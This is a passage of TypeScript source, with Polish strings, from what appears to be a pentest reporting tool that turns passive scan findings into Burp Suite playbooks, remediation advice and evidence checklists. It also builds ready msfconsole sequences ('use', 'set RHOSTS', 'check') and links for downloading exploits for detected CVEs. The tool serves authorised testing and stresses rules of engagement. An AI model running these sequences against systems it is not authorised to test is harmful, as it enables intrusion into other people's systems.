  burp.push("Kolejność w Burpie krok po kroku: 1) ustaw Scope na cel, 2) przejrzyj Site map/HTTP history z tego skanowania, 3) jedno żądanie w Repeaterze z payloadem z PoC, 4) Intruder tylko po potwierdzeniu podatnego parametru w Repeaterze, 5) Collaborator tylko dla podejrzanych wywołań zwrotnych, 6) Save items jako dowód po każdym potwierdzonym ustaleniu.");
  burp.push("Workspace i zapis: utwórz osobny projekt Burpa dla tego celu, oznaczaj żądania kolorami (czerwony = potwierdzona podatność, żółty = hipoteza do sprawdzenia, zielony = czysty odczyt), a po każdej sesji zapisuj Save items razem z komendą z terminala, która wywołała ruch.");
  burp.push("Bazy danych a Burp: Burp dotyczy HTTP(S) — dla baz (PostgreSQL/MySQL/Redis/Mongo/Elastic) nie ma testów w Repeaterze; tamtejszy dowód to banner/wersja (nmap -sV) i wynik logowania własnym kontem testowym z terminala, zapisane jak komenda + czas + wynik.");

  {
    const cmdHostP = f.hostname || (f.ip && f.ip.includes(":") ? `[${f.ip}]` : f.ip || "<host>");
    const riskyPlay = (f.portDetails || []).filter(p3 => ["critical", "high"].includes(portInfo(p3.port).risk)).slice(0, 6);
    if (riskyPlay.length) add("🧰 Playbook per usługa (test → narzędzie → dowód)", riskyPlay.map(p3 => {
      const meta = portInfo(p3.port);
      const hint = (PORT_COMMANDS[p3.port] || PORT_TEST_HINTS[meta.category] || PORT_TEST_HINTS["Inne"]).replace(/\{port\}/g, String(p3.port)).replace(/\{host\}/g, cmdHostP);
      const webLike = [80, 443, 8080, 8443, 8000, 8888, 9000, 7001, 9200, 2375, 2376].includes(p3.port);
      return `${p3.port}/tcp · ${p3.service || meta.service}${p3.product ? ` (${p3.product}${p3.version ? ` ${p3.version}` : ""})` : ""} [${PORT_RISK_LABEL[meta.risk]}]\n   test: ${hint}\n   narzędzie: ${webLike ? "Burp Suite (HTTP history → Repeater; Intruder tylko z payloadem z PoC)" : "nmap -sV + narzędzie natywne usługi (banner/anon. dostęp)"}\n   dowód do raportu: banner i wersja usługi + status odpowiedzi testu`;
    }).join("\n"));
  }
  {
    const ev: string[] = [];
    const confHosts = (f.takeoverDetails || []).filter(d => d.state === "confirmed").map(d => d.host);
    if (confHosts.length) ev.push(`Subdomain takeover potwierdzony: ${confHosts.join(", ")}`);
    if (f.zoneTransfer?.length) ev.push(`AXFR: ${f.zoneTransfer.length} rekordów strefy ujawnionych publicznie — zapisz: dig AXFR @<NS> <domena> (pierwsze rekordy)`);
    if (f.serverHeader || f.poweredBy) ev.push(`Banner HTTP: ${[f.serverHeader, f.poweredBy].filter(Boolean).join(" · ")} — zapisz: curl -skI https://<host>/`);
    const vers = uniq((f.technologies || []).filter(t => t.version).map(t => `${t.name} ${t.version}`));
    if (vers.length) ev.push(`Wykryte wersje (fingerprint): ${vers.slice(0, 10).join(", ")} — potwierdź plikiem readme/changelog albo nmap -sV`);
    if (f.kevCves?.length) ev.push(`CISA KEV pasuje do celu: ${f.kevCves.join(", ")} — zapisz banner wersji usługi i wynik check/Repeatera`);
    if (f.otxPulses) ev.push(`AlienVault OTX: ${f.otxPulses} pulsów${f.otxMalwareCount ? `, ${f.otxMalwareCount} próbek malware` : ""}`);
    if (f.dnsblListed?.length) ev.push(`DNSBL: wpisy na ${f.dnsblListed.length} listach (${f.dnsblListed.slice(0, 5).join(", ")}) — zapisz kody odpowiedzi per lista`);
    if (f.tlsLatest?.issuer) ev.push(`Certyfikat TLS: wystawca ${f.tlsLatest.issuer}${f.tlsLatest.notAfter ? `, ważny do ${f.tlsLatest.notAfter}` : ""}`);
    if (f.securityScore !== undefined && f.securityScore < 75) ev.push(`Słabe nagłówki bezpieczeństwa: ${f.securityScore}% (${(f.securityHeadersFound || []).length}/${f.securityHeaderCount || 0}) — zapisz: curl -skI https://<host>/`);
    { const eolEv = (f.eolStatus || []).filter(e => !e.supported); if (eolEv.length) ev.push(`Wersje po EOL: ${eolEv.slice(0, 5).map(e => `${e.name} ${e.version}`).join(", ")} — zapisz: banner/plik wersji`); }
    { const wpEv = (f.wpChecks || []).filter(c => c.outdated); if (wpEv.length) ev.push(`Nieaktualne komponenty WordPress: ${wpEv.slice(0, 5).map(c => c.slug).join(", ")} — zapisz: parametr ?ver= z HTML`); }
    if (f.certExpired) ev.push(`Wygasłe certyfikaty w CT: ${f.certExpired} — zapisz: openssl s_client (dates/issuer/SAN) na żywo`);
    if (f.dnssecOk === false) ev.push("Brak potwierdzenia DNSSEC (AD) — zapisz: dig +dnssec SOA <domena> (flaga AD w nagłówku)");
    if (f.certWildcard) ev.push(`Certyfikaty wildcard w CT: ${f.certWildcard} — zapisz: openssl s_client (daty/issuer/SAN) na żywo`);
    if (f.httpRedirects?.length) ev.push(`Łańcuch przekierowań HTTP: ${f.httpRedirects.join(" → ")} — zapisz: curl -sI http://<host>/ (Location per hop)`);
    { const dbEvPorts = (f.openPorts || []).filter(p9 => [3306, 5432, 6379, 27017, 9200, 1433, 1521, 5984, 9042, 8086, 7474].includes(p9)); const dbVers = (f.portDetails || []).filter(p9 => dbEvPorts.includes(p9.port) && p9.version).map(p9 => `${p9.port}: ${p9.product || p9.service} ${p9.version}`); if (dbEvPorts.length) ev.push(`Bazy danych na publicznych portach: ${dbEvPorts.join(", ")}${dbVers.length ? ` · wersje z bannera: ${dbVers.join("; ")} (porównaj z progami CVE)` : ""} — zapisz: banner/wersja per port (nmap -sV) i czy wymagają uwierzytelnienia`); }
    if (dmarcPolicyWeak(f)) ev.push(`DMARC (${f.dmarcTestMode ? "tryb testowy t=y" : f.dmarcPolicy || "brak"}) — zapisz: dig +short TXT _dmarc.${f.baseDomain || f.hostname || "<domena>"}`);
    if (f.mainCname) ev.push(`CNAME celu: ${f.mainCname} — zapisz: dig +short CNAME <host>`);
    if (ev.length) add("🧾 Dowody (evidence) — kluczowe obserwacje", ev.map(line => `• ${line}`).join("\n") + "\nZałącz zrzuty/odpowiedzi z kart źródłowych jako dowody w raporcie końcowym.");
  }
  {
    const fix: string[] = [];
    if (f.kevCves?.length) fix.push(`Załataj w pierwszej kolejności KEV: ${f.kevCves.slice(0, 8).join(", ")} (aktywna eksploatacja). Kolejność dla administratora: 1) potwierdź wersję usługi na hoście, 2) zastosuj poprawkę dostawcy albo czasowo wyłącz ekspozycję (firewall/VPN), 3) po aktualizacji przeskanuj ponownie i załącz dowód nowej wersji.`);
    else if ((f.cveDetails || []).some(c => (c.cvss || 0) >= 9)) fix.push("Załataj CVE o CVSS ≥ 9 przed kolejnym przeglądem; potwierdzone wersje z sekcji Podatności.");
    if ((f.takeoverDetails || []).some(d => d.state === "confirmed")) fix.push("Odzyskaj zasoby takeover / usuń osierocone CNAME i delegacje NS.");
    if (f.zoneTransfer?.length) fix.push("Zamknij AXFR dla niezaufanych klientów. Kroki: 1) ogranicz transfery strefy do adresów serwerów secondary (allowlist), 2) wyłącz AXFR dla internetu, 3) zrestartuj usługę DNS, 4) przetestuj z zewnątrz (dig AXFR musi zwrócić odmowę).");
    if ((f.portDetails || []).some(p4 => portInfo(p4.port).risk === "critical")) fix.push("Usługi o ryzyku krytycznym przenieś do sieci prywatnej/VPN z uwierzytelnianiem.");
    if (f.openAdminPanels?.length) fix.push("Panele admin: 1) wystaw je tylko przez VPN albo z allowlistą IP biura, 2) włącz MFA dla kont administratorów, 3) zmień hasła na unikalne z managera haseł.");
    if ((f.eolStatus || []).some(e => !e.supported)) fix.push("Zaplanuj migrację produktów po EOL (brak poprawek bezpieczeństwa).");
    if (f.wpChecks?.some(c => c.outdated)) fix.push("Zaktualizuj wtyczki/motywy WordPress; usuń porzucone komponenty.");
    if (f.htmlSecrets?.length) fix.push("Rotuj wykryte sekrety/tokeny. Kroki: 1) unieważnij/rotuj klucz u dostawcy, 2) usuń go z kodu i z historii repozytorium (przepisz historię), 3) przenieś sekrety do zmiennych środowiskowych poza repozytorium.");
    if (f.corsIssues?.length) fix.push("Zawęź CORS: konkretne dozwolone Originy, bez wildcard przy credentials.");
    if (f.cookieIssues?.length) fix.push("Ustaw Secure/HttpOnly/SameSite dla cookies sesyjnych.");
    if (f.securityScore !== undefined && f.securityScore < 75) fix.push("Wdróż nagłówki bezpieczeństwa w kolejności: najpierw HSTS i X-Content-Type-Options (szybkie, niskie ryzyko), potem CSP najpierw w trybie raportowania (Content-Security-Policy-Report-Only), a po analizie naruszeń włącz egzekwowanie.");
    if (f.otxMalwareCount) fix.push("Sprawdź korelację z OTX (malware C2/phishing): logi, połączenia wychodzące, IOC z pulsów; izoluj host przy aktywnym C2.");
    if (f.dnsblListed?.length) fix.push("Wyjaśnij wpisy DNSBL i usuń przyczynę (spam/compromised). Kolejność: 1) sprawdź logi poczty i formularze, 2) poczekaj na czystość ruchu, 3) złóż delistę per lista (linki w sekcji reputacji), 4) monitoruj ponowne wpisy.");
    if (f.mixedContent?.length) fix.push("Mixed content: przenieś wszystkie zasoby i linki z HTTP na HTTPS (szczególnie skrypty i formularze logowania) — inaczej przeglądarka je zablokuje albo atakujący podstawi je po drodze.");
    if (f.sriIssues?.length) fix.push(`SRI dla skryptów z CDN: dodaj integrity="sha256-…" i crossorigin="anonymous" dla ${f.sriIssues.slice(0, 3).join(", ")} albo hostuj te biblioteki u siebie.`);
    if (f.hostname && !f.securityTxt?.length) fix.push("security.txt: opublikuj /.well-known/security.txt z adresem kontaktowym ds. bezpieczeństwa (format RFC 9116) — ułatwia odpowiedzialne zgłoszenia bez ujawniania infrastruktury.");
    if (dmarcPolicyWeak(f)) fix.push("DMARC krok po kroku: 1) dodaj skrzynkę raportów rua i zbierz raporty przez 2–4 tygodnie, 2) popraw SPF/DKIM dla wszystkich źródeł poczty, 3) ustaw p=quarantine i obserwuj ruch, 4) zakończ na p=reject; wyłącz tryb testowy t=y po analizie.");
    if (f.pageInfo?.sourceMaps?.length) fix.push("Source mapy: wyłącz ich publikację na produkcji (budowanie bez sourcemap albo wysyłanie map tylko na serwer błędów) — mapa ujawnia kod źródłowy aplikacji.");
    if (f.httpRedirects?.length) fix.push("Przekierowania: udokumentuj każdy hop (cel końcowy ma być oczekiwany); zbędne łańcuchy (wiele 301 pod rząd) skróć do jednego przekierowania na ostateczny adres HTTPS.");
    if ((f.openPorts || []).some(p9 => [3306, 5432, 6379, 27017, 9200, 1433, 1521, 5984, 9042, 8086, 7474].includes(p9))) fix.push("Bazy danych: zamknij porty baz danych przed internetem (dostęp tylko z sieci aplikacji/VPN/bastionu), włącz uwierzytelnianie i TLS; publiczna baza bez uwierzytelnienia = natychmiastowa eskalacja.");
    if (fix.length) add("🛠️ Rekomendacje naprawcze (dla właściciela systemu)", fix.map((line, idx) => `${idx + 1}. ${line}`).join("\n"));
  }
  const kill: string[] = [];
  const baseForDig = f.baseDomain || f.hostname || "<domena>";
  const cmdHost2 = f.hostname || (f.ip && f.ip.includes(":") ? `[${f.ip}]` : f.ip || "<host>");
  if ((f.takeoverDetails || []).some(d => d.state === "confirmed")) kill.push(`TAKEOVER POTWIERDZONY: odzyskaj zasób hostingowy lub usuń CNAME; weryfikacja: dig +short CNAME <host> · curl -sI https://${baseForDig}/ — dowód: zrzut odpowiedzi przejęcia`);
  else if ((f.takeoverDetails || []).some(d => d.state === "dangling")) kill.push(`Dangling CNAME/NS (${takeoverCount(f)}): sprawdź, czy nazwa usługi jest wolna (dig +short <subdomena>), przejmij albo usuń rekord — to najtańsza realna droga do przejęcia hosta (działaj tylko w granicach RoE).`);
  if (f.zoneTransfer?.length) kill.push(`AXFR: pełna mapa strefy — dig AXFR @<NS> ${baseForDig} · przeanalizuj rekordy wewnętrzne (SRV/TXT/dev) jako cele dalszych testów. Dowód: zapisany wynik dig AXFR.`);
  if (f.kevCves?.length) kill.push(`KEV (${f.kevCves.length}): aktywnie wykorzystywane CVE — terminal: searchsploit <CVE>; potwierdź wersję bannerem (nmap -sV -p <port> ${cmdHost2}), potem nieinwazyjny PoC w Burp Repeaterze. Dowód: banner wersji przed i po poprawce.`);
  else if (f.cveDetails?.some(c => (c.cvss || 0) >= 9)) kill.push("CVE krytyczne (CVSS ≥ 9): jak wyżej — wersja → PoC → Repeater/Intruder na parametrze z PoC.");
  if ((f.portDetails || []).some(p2 => ["critical", "high"].includes(portInfo(p2.port).risk))) kill.push(`Usługi krytyczne/wysokie: komendy w sekcji „🛠️ Komendy weryfikacji portów” — najpierw banner/wersja, potem anon. dostęp, domyślne dane i uwierzytelnianie.`);
  if (f.openAdminPanels?.length) kill.push(`Panele admin (${f.openAdminPanels.slice(0, 5).join(", ")}): Burp Intercept logowania, polityka haseł/MFA, IP allowlist/VPN — bez brute-force bez pisemnego RoE. Dowód: strona logowania + potwierdzenie wdrożenia MFA.`);
  if ((f.eolStatus || []).some(e => !e.supported)) kill.push("Wersje po EOL: brak poprawek = wyższy priorytet CVE; oceń ekspozycję i migrację, koreluj z exploitami dla wersji.");
  if (f.wpChecks?.some(c => c.outdated)) kill.push("WordPress: nieaktualne wtyczki/motywy — WPScan (api token) + CVE per komponent; Burp Intruder na ?ver= do potwierdzenia wersji.");
  if (f.htmlSecrets?.length) kill.push(`Sekrety w HTML (${f.htmlSecrets.length}): korelacja w Burp HTTP history; rotacja klucza przed dalszymi testami.`);
  if (f.pageInfo?.endpoints?.length || f.pageInfo?.forms) kill.push("Web: endpointy/formularze z JS — Burp: autoryzacja/IDOR (zmiana tokenu i ID), CSRF, walidacja; metody PUT/DELETE tylko w RoE. Dowód: żądanie i odpowiedź z Burpa dla każdego potwierdzonego przypadku.");
  if (f.corsIssues?.length || f.cookieIssues?.length || (f.securityScore !== undefined && f.securityScore < 75)) kill.push("Hardening web: CORS (Origin w Repeaterze), flagi cookies sesyjnych, nagłówki bezpieczeństwa — kolejność po wektorach z PoC.");
  if (f.certExpired) kill.push("Wygasłe certyfikaty w CT: sprawdź daty na żywo (openssl) i odnów łańcuch TLS. Dowód: daty certyfikatu z s_client.");
  if (f.dnsblListed?.length) kill.push("Reputacja DNSBL: znajdź przyczynę w logach poczty/formularzy, usuń ją i dopiero wtedy składaj delisty. Dowód: czyste logi + potwierdzenia delisty.");
  if (f.pageInfo?.sourceMaps?.length) kill.push("Source mapy: pobierz z HTTP history i przeszukaj źródła (gitleaks) przed testem funkcjonalnym. Dowód: lista sekretów/endpointów z mapy.");
  if (f.httpRedirects?.length) kill.push("Łańcuch przekierowań: przejdź każdy hop (curl -sI) i potwierdź cel końcowy. Dowód: lista 301/302 z nagłówkami Location.");
  if ((f.openPorts || []).some(p9 => [3306, 5432, 6379, 27017, 9200, 1433, 1521, 5984, 9042, 8086, 7474].includes(p9))) kill.push("Bazy danych na publicznych portach: najpierw ustal wersję i czy wymagają hasła (banner + logowanie własnym kontem testowym). Dowód: wersja z nmap -sV i wynik próby połączenia bez danych.");
  if (f.mainCname) kill.push(`CNAME celu prowadzi do ${f.mainCname}: sprawdź własność i usługę docelową (dangling/hosting) przed testami hosta. Dowód: dig +short CNAME <host>.`);
  if (kill.length) add("🎯 Kolejność działań pentestera (od największego wpływu)", kill.map((line, idx) => `${idx + 1}. ${line}`).join("\n"));
  add("🧰 Arsenał Kali Linux — narzędzia, komendy i opisy dopasowane do tego celu (odczyt → weryfikacja wersji → PoC)", kaliArsenalHtml(f), true);
  add("🧾 Metodologia, źródła i ograniczenia", "CO ROBI SKANER (pasywnie, bez exploitowania): zbiera fakty z publicznych źródeł (Shodan InternetDB, RIPEstat/BGP, RDAP, DoH Google/Cloudflare, logi CT crt.sh/certspotter, AlienVault OTX, HackerTarget, DNSBL, NVD/CIRCL/CVE.org, endoflife.date, WordPress.org) oraz odczytuje nagłówki, HTML i certyfikaty usług webowych.\nCZEGO NIE ROBI: nie loguje się na konta, nie łamie haseł, nie wysyła payloadów exploitów i nie wykonuje ataków — sekcje PoC i narzędzi to wskazówki do ręcznej weryfikacji w uzgodnionym zakresie.\nJAK CZYTAĆ WYNIKI: pewność obserwacji (otwarty port, nagłówek, rekord DNS) jest wysoka, ale dopasowanie CVE do wersji z bannera to hipoteza — zawsze potwierdzaj wersję drugim źródłem (nmap -sV, plik readme/changelog, odpowiedź aplikacji). Dane historyczne (OTX, BGP, Wayback, CT) mogą być nieaktualne albo dotyczyć współdzielonego hostingu — traktuj je jako wskazówki do skorelowania z logami celu.\nŚWIEŻOŚĆ: wynik jest migawką z chwili skanowania; przy podejrzeniu zmiany infrastruktury przeskanuj ponownie (porównanie z poprzednim skanem pokaże deltę). Kolejność kart odzwierciedla tok pracy pentestera: najpierw fakty pasywne (ta karta), potem potwierdzenie na żywo narzędziami z arsenału, a na końcu PoC w labie/stagingu.");
  add("⚠️ Bezpieczeństwo testów PoC (rules of engagement)", "ZASADY BEZPIECZNEJ WERYFIKACJI (RoE): 1) Zakres na piśmie: dozwolone hosty, porty, techniki i okno czasowe — poza zakresem nie testujesz niczego, także „tylko sprawdzę”. 2) Środowisko: produkcję testuj nieinwazyjnie (check, banner, odczyt), pełne PoC najpierw na kopii/stagingu; zatrzymaj test przy oznakach wpływu na produkcję. 3) Zakazy domyślne: bez DoS, bez brute-force i credential stuffing na prawdziwych kontach, bez destrukcji i ekstrakcji danych, bez zmieniania danych produkcyjnych. 4) Tempo: małe, ręczne kroki (jedna zmienna naraz), przerwa przy błędach 5xx albo wzroście obciążenia; uzgodnij kontakt alarmowy po stronie właściciela. 5) Dowody i higiena: zapisuj komendę, czas i odpowiedź dla każdego ustalenia; sekrety z testów nie trafiają do raportu wprost (tylko zredagowane). 6) Po teście: doprowadź środowisko do stanu początkowego, usuń konta testowe i zgłoś krytyczne ustalenia od razu, nie dopiero w raporcie końcowym. Przy podejrzeniu aktywnego włamania (nietypowy ruch, obce sesje) przerwij testy i od razu eskaluj do właściciela — to nie jest już zwykły test, tylko incydent. Dokumentuj komunikację (kto, kiedy, co uzgodniono) razem z dowodami. Dane osobowe znalezione w testach zgłaszaj tylko kanałem uzgodnionym z właścicielem i nie kopiuj ich do raportu wprost.");
  {
    const msfBlock: string[] = [];
    for (const c of f.cveDetails?.slice(0, 2) || []) {
      const links = f.exploitPoCs?.[c.id.toUpperCase()] || [];
      const msfLink = links.find(l => l.source.startsWith("Metasploit (GitHub)"));
      const hasAnyMsf = links.some(l => l.source.startsWith("Metasploit"));
      msfBlock.push(`# ${c.id}`);
      if (!hasAnyMsf) msfBlock.push("# brak modułu MSF dla tego CVE (zweryfikowano drzewo frameworka) — poniższe search jest opcjonalne; oczekiwany pusty wynik");
      msfBlock.push(`search cve:${cveNumber(c.id)}`);
      if (msfLink) {
        const modPath = msfLink.url.match(/metasploit-framework\/blob\/[^/]+\/modules\/(.*)\.rb$/)?.[1]?.replace(/^exploits\//, "exploit/");
        msfBlock.push("# jeśli lokalna konsola nie widzi modułu (drzewo synchronizowane z master): git pull we frameworku i restart msfconsole (albo reload_all)");
        if (modPath) msfBlock.push(`use ${modPath}`, `set RHOSTS ${f.hostname || f.ip || "<cel>"}`, msfLink.url.includes("/auxiliary/") ? "run" : "check");
      } else if (!hasAnyMsf) {
        const fixM = (c.description || "").match(/upgrade to (?:version )?([0-9][0-9.]*)/i) || (c.description || "").match(/fixed in (?:version )?([0-9][0-9.]*)/i);
        const fixVer = fixM?.[1] || (c.affected || []).map(a => a.match(/<([0-9][0-9.]*)/)?.[1]).find(Boolean);
        if (fixVer) msfBlock.push(`# poprawka dostawcy: wersja ${fixVer} (${fixM ? "z opisu CVE" : "z konfiguracji CPE/NVD"}; porównaj z wykrytą wersją celu)`);
        const tokPool = `${c.title || ""} ${(c.description || "").slice(0, 300)}`.toLowerCase().split(/[^a-z0-9_]+/).filter(w => w.length >= 4);
        const genericTok = ["apache", "microsoft", "oracle", "ibm", "cisco", "linux", "windows", "server", "http", "https", "remote", "code", "execution", "vulnerability", "allows", "attacker", "users", "version", "versions", "through"];
        const tok = tokPool.find(w => w.includes("_")) || tokPool.find(w => /\d/.test(w) && !genericTok.includes(w)) || tokPool.find(w => w.length >= 5 && !genericTok.includes(w)) || "";
        if (tok) msfBlock.push(`# opcjonalnie, gdyby search cve był pusty: search ${tok}`);
      }
    }
    if (msfBlock.length) add("⌨️ msfconsole — gotowa sekwencja dla CVE", msfBlock.join("\n") + "\nWklejaj linie po jednej; 'check' dla modułów typu exploit, które obsługują tę funkcję (dla auxiliary: run).");
  }
  add("🧰 Burp Suite — co możesz zrobić z tą wiedzą (cel → narzędzie → efekt → dowód)", burpWhatCanIDo(f));
  add("🧰 Burp Suite — konfiguracja projektu, scope, proxy, sesja, BApps (krok po kroku)", burpSetupGuide(f));
  add("🧪 Burp Suite — jak wykorzystać te dane", burp.map((line, idx) => `${idx + 1}. ${line.replace(/^\d+\.\s+/, "")}`).join("\n"));
  add("🧩 Burp Suite — BApps i technika pod wykryty stack", burpStackPlaybook(f).map(line => `• ${line}`).join("\n"));
  add("🧩 Burp Suite — co zrobić z ustaleniami tego skanu (ustalenie → akcja → dowód)", burpFindingPlaybook(f).join("\n"));
  add("🧪 Burp Repeater — gotowe szkice żądań (Raw)", burpRawTemplates(f));
  add("🔬 Plan testów per technologia (co / czym / dowód)", techPentestChecklist(f).join("\n"));
  add("🧭 OWASP Top 10 (2021) — sygnały w tym celu, test w Burp, wymagany dowód", owaspTop10Checklist(f).join("\n"));
  add("🎖️ MITRE ATT&CK — techniki dopasowane do sygnałów (hipoteza → test → dowód)", attackTechniques(f).join("\n"));
  add("⛓️ Łańcuchy ataku / scenariusze (co z czym łączyć)", attackChains(f).join("\n"));
  if (f.pageInfo?.sourceMaps?.length) next.push("Pobierz source mapy z HTTP history i przeszukaj źródła pod endpointy/sekrety (gitleaks) — mapa dowodzi struktury aplikacji.");
  if (f.certExpired) next.push("Sprawdź na żywo daty i SAN-y certyfikatu (openssl s_client) i zaplanuj odnowienie łańcucha TLS.");
  if (f.dnssecOk === false) next.push("Podpisz strefę DNSSEC albo sprawdź delegację/DS u rejestratora (dig +dnssec).");
  if (f.httpRedirects?.length) next.push("Przejdź łańcuch przekierowań krok po kroku (curl -sI) i potwierdź cel końcowy każdego hopa.");
  if ((f.openPorts || []).some(p9 => [3306, 5432, 6379, 27017, 9200, 1433, 1521, 5984, 9042, 8086, 7474].includes(p9))) next.push("Dla każdej otwartej bazy ustal wersję (nmap -sV) i czy wymaga hasła; wynik zapisz jako dowód przed dalszymi testami.");
  if (f.mainCname) next.push("Sprawdź docelowy host z CNAME celu pod kątem własności/usługi (dig +short CNAME).");
  if (next.length) add("Szybkie testy / dalsze kroki", "Zacznij od góry listy (największy wpływ). Każdy punkt to jeden konkretny test do wykonania na celu:\n" + next.join("\n"));
  {
    const hostB = f.hostname || (f.ip && f.ip.includes(":") ? `[${f.ip}]` : f.ip || "[cel]");
    const baseB = f.baseDomain || f.hostname || "[domena]";
    let originB = `https://${hostB}`;
    try { if (f.httpFinalUrl) originB = new URL(f.httpFinalUrl).origin; } catch {}
    const portsB = (f.openPorts || []).slice().sort((a, b) => a - b).join(",");
    const baseline: string[] = [
      `1. Zakres i higiena (RoE): zapisz dozwolone hosty/porty/techniki i okno czasowe; ustaw Scope w Burpie na ${originB}${baseB !== hostB ? ` oraz ${baseB}` : ""}; przygotuj katalog na dowody (komenda + czas + output).`,
      `2. Potwierdź usługi i wersje na żywo: nmap -sV -sC -Pn -p ${portsB || "80,443"} -oN nmap-${hostB}.txt ${hostB} · whatweb -a 3 ${originB}/ · curl -skI ${originB}/ (nagłówki, przekierowania, cookies, nagłówki bezpieczeństwa).`,
      `3. DNS, poczta i TLS: dig +short A/AAAA/CNAME/MX/TXT ${hostB} · dig +short TXT _dmarc.${baseB} · dig +short CAA ${baseB} · echo | openssl s_client -connect ${hostB}:443 -servername ${hostB} 2>/dev/null | openssl x509 -noout -subject -issuer -dates -ext subjectAltName · testssl.sh --full ${hostB}:443.`,
      "4. Mapa aplikacji w Burpie: Proxy → HTTP history + Site map (przejdź stronę ręcznie, w tym formularze i logowanie); oznacz endpointy/parametry z JS; sprawdź autoryzację (Autorize sesja A vs B), ukryte parametry (Param Miner) i sekrety w JS/source mapach (gitleaks).",
      "5. Podatności i PoC: dopasuj wykryte wersje do CVE/EOL (NVD/OSV/endoflife.date) i pobierz PoC z sekcji CVE/Exploit matrix (⤓) albo searchsploit [aplikacja] [wersja] / searchsploit [CVE]; nieinwazyjny check: msfconsole check lub nuclei -id [CVE] -rl 10; na produkcji tylko żądanie 1:1 w Repeaterze, pełny exploit najpierw na kopii/labie.",
      "6. Ekspozycja sieciowa i dostęp: dla każdego portu krytycznego/wysokiego sprawdź banner i czy wymaga uwierzytelnienia (anonimowy odczyt = krytyczne; bez pobierania danych); panele administracyjne — MFA/allowlist i polityka haseł (bez brute-force poza RoE).",
      "7. Dowody i raport: dla każdego ustalenia zapisz komendę/żądanie, czas, odpowiedź (zredagowaną), wpływ i rekomendację; oddziel fakty od hipotez; po teście usuń konta testowe i zgłoś krytyczne ustalenia od razu.",
      "Zasada: brak sygnału w danych pasywnych ≠ brak podatności. Każdy krok wykonuj wyłącznie w uzgodnionym zakresie (RoE), z kontrolowanym tempem i bez DoS/brute-force; pełny arsenał z komendami „Kopiuj” znajduje się w sekcji „🧰 Arsenał Kali Linux” powyżej.",
    ];
    add("✅ Baseline / checklista pentestera na każdy cel (zawsze aktualna — od czego zacząć i jak zbierać dowody)", baseline.join("\n"));
  }
  if (rows.length <= 1) add("Brak danych pasywnych dla celu", "Źródła pasywne nie zwróciły danych o tym celu w tej sesji (możliwy brak DNS/HTTP/OSINT albo blokada źródeł). To nie jest dowód bezpieczeństwa — brak danych ≠ brak podatności.\n→ Baseline w uzgodnionym zakresie: nmap -sV -Pn <cel>, whatweb/nagłówki (curl -skI), certyfikat TLS (openssl s_client), DNS (dig A/AAAA/MX/TXT/NS/CAA), wersje aplikacji vs endoflife.date/NVD; dla web: Burp Target → Scope → HTTP history i Site map.");
  return { title: "🗺️ Attack surface — dla pentestera", rows };
}
function takeoverCount(f: Facts): number {
  return uniq([...(f.takeoverCandidates || []), ...(f.takeoverDetails || []).filter(d => d.state === "dangling").map(d => d.host)]).length;
}
function buildCveLinks(f: Facts): Card | null {
  const ids = uniq([...(f.cveDetails || []).map(c => c.id), ...(f.cves || [])]).slice(0, 25);
  if (!ids.length) return null;
  const links: string[] = [];
  const add = (label: string, url: string) => links.push(`<a class="ext" href="${esc(url)}" target="_blank" rel="noopener noreferrer">${esc(label)}</a>`);
  for (const id of ids.slice(0, 12)) {
    for (const l of f.exploitPoCs?.[id] || []) add(`${id} ✅ (${l.source}: ${l.label.slice(0, 44)})`, exploitDownloadHref(l.url));
  }
  if (f.cveDetails?.some(c => c.refs?.length)) {
    const interesting = f.cveDetails
      .flatMap(c => (c.refs || []).filter(r => isDirectExploitRef(r)).map(r => ({ cve: c.id, url: r })))
      .slice(0, 10);
    for (const ref of interesting) add(`${ref.cve} (${exploitRefLabel(ref.url)})`, exploitDownloadHref(ref.url));
  }
  const rows: Row[] = [];
  if (links.length) rows.push({ k: "Otwórz (tylko pobrania exploitów)", v: links.join(" · "), html: true });
  {
    const searchLinks: string[] = [];
    for (const id of ids.slice(0, 12)) {
      if ((f.exploitPoCs?.[id] || []).length) continue;
      searchLinks.push(`<b>${esc(id)}</b>: ${cveSearchLinksHtml(id)}`);
    }
    if (searchLinks.length) rows.push({ k: "Szukaj gotowych payloadów dla CVE (gdy brak zweryfikowanego PoC)", v: searchLinks.join("<br>"), html: true });
  }
  {
    const versionBlock = appVersionExploitHtml(f, 12);
    if (versionBlock) rows.push({ k: "Exploity i wyszukiwarki payloadów dla wykrytych wersji aplikacji", v: versionBlock, html: true });
  }
  rows.push({ k: "Offline (Kali / msfconsole)", v: "searchsploit <CVE> — lokalna baza Exploit-DB. W msfconsole: search cve:<rrrr-nnnn> (np. search cve:2021-44228), potem use <moduł> i set RHOSTS <cel>. Po pobraniu exploitu sprawdź wersję docelową w nagłówku pliku i przetestuj najpierw w labie/stagingu. W Burp Suite: payload z PoC do Repeatera (1:1), Intruder tylko na parametrze wskazanym w PoC." });
  return { title: "🔗 CVE — źródła i PoC", rows };
}
function buildLinks(f: Facts): Card {
  const links: string[] = [];
  const add = (label: string, url: string) => links.push(`<a class="ext" href="${url}" target="_blank" rel="noopener noreferrer">${esc(label)}</a>`);
  if (f.ip) {
    const ip = encodeURIComponent(f.ip);
    add("Shodan", `https://www.shodan.io/host/${ip}`);
    add("Censys", `https://search.censys.io/hosts/${ip}`);
    add("VirusTotal", `https://www.virustotal.com/gui/ip-address/${ip}`);
    add("AbuseIPDB", `https://www.abuseipdb.com/check/${ip}`);
    add("AlienVault OTX", `https://otx.alienvault.com/indicator/ip/${ip}`);
    add("GreyNoise", `https://viz.greynoise.io/ip/${ip}`);
    add("URLhaus", `https://urlhaus.abuse.ch/browse.php?search=${ip}`);
    add("ThreatFox", `https://threatfox.abuse.ch/browse.php?search=ioc:${ip}`);
    add("URLScan IP", `https://urlscan.io/ip/${ip}`);
    add("RIPEstat", `https://stat.ripe.net/${ip}`);
  }
  const asn = asnNumber(f.asn);
  if (asn) {
    add("BGP.tools ASN", `https://bgp.tools/as/${encodeURIComponent(asn)}`);
    add("PeeringDB", `https://www.peeringdb.com/asn/${encodeURIComponent(asn)}`);
  }
  if (f.prefix) add("BGP.tools prefix", `https://bgp.tools/prefix/${encodeURIComponent(f.prefix)}`);
  if (f.hostname) {
    const h = encodeURIComponent(f.hostname);
    add("crt.sh", `https://crt.sh/?q=${h}`);
    add("SecurityTrails", `https://securitytrails.com/domain/${h}/dns`);
    add("URLScan domena", `https://urlscan.io/domain/${h}`);
    add("MXToolbox", `https://mxtoolbox.com/SuperTool.aspx?action=dns%3a${h}`);
    add("Wayback", `https://web.archive.org/web/*/${h}/*`);
  }
